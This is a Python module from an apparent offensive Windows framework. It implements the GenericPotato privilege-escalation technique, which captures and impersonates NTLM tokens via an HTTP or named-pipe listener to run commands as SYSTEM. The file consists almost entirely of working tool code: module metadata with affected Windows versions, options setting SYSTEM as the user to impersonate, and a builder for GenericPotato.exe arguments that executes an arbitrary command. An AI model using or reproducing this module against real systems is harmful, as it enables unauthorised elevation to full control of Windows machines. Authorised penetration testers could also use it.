"""
winxploit.modules.escalation.potato.generic_potato - GenericPotato
===================================================================

Implements the GenericPotato privilege escalation technique which uses
HTTP or named pipe listeners to capture and impersonate NTLM
authentication tokens.

**Mechanism**: GenericPotato sets up an HTTP server or named pipe listener
and waits for a privileged process to authenticate.  When authentication
occurs, the captured NTLM token is impersonated to execute commands as
SYSTEM.  The trigger mechanism is flexible -- any method that coerces a
privileged service to authenticate (e.g. SSRF, file write to UNC path)
can be used.

This variant is highly flexible but requires an external trigger to
force authentication to the listener.

Affected OS: Windows 10 (1607+), Windows 11, Windows Server 2016-2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class GenericPotato(PotatoModuleBase):
    """GenericPotato privilege escalation via HTTP or named pipe
    impersonation.

    This is a flexible variant that provides the impersonation mechanism
    but relies on external triggers (SSRF, UNC path coercion, etc.) to
    force a privileged service to authenticate to its listener.  This
    makes it highly adaptable but requires more manual setup than
    self-triggering variants.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/generic_potato"
    description = (
        "GenericPotato -- HTTP/named pipe NTLM impersonation with "
        "flexible trigger mechanism"
    )
    authors = ["@micahvandeusen", "Hackchive Labs"]
    references = [
        "https://github.com/micahvandeusen/GenericPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (GenericPotato executable)",
        "HTTP or named pipe listener",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607+)",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "generic_potato"
    variant_binary = "GenericPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="TRIGGER_MODE",
            description="Trigger mode: HTTP or NamedPipe",
            option_type=OptionType.ENUM,
            required=False,
            default="HTTP",
            choices=["HTTP", "NamedPipe"],
        )
        self.register_option(
            name="IMPERSONATE_USER",
            description="User to impersonate (default: SYSTEM via token)",
            option_type=OptionType.STRING,
            required=False,
            default="NT AUTHORITY\\SYSTEM",
        )
        self.register_option(
            name="PIPE_NAME",
            description="Named pipe name (for NamedPipe trigger mode)",
            option_type=OptionType.STRING,
            required=False,
            default="GenericPotato",
        )

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build GenericPotato command-line arguments."""
        command = self.get_option("COMMAND")
        port = self.get_option("LISTENER_PORT")
        mode = self.get_option("TRIGGER_MODE")
        pipe_name = self.get_option("PIPE_NAME")

        args = [
            f'-e "{command}"',
        ]

        if mode == "HTTP":
            args.append("-m HTTP")
            if port:
                args.append(f"-p {port}")
        else:
            args.append("-m NamedPipe")
            if pipe_name:
                args.append(f'-n "{pipe_name}"')

        return " ".join(args)
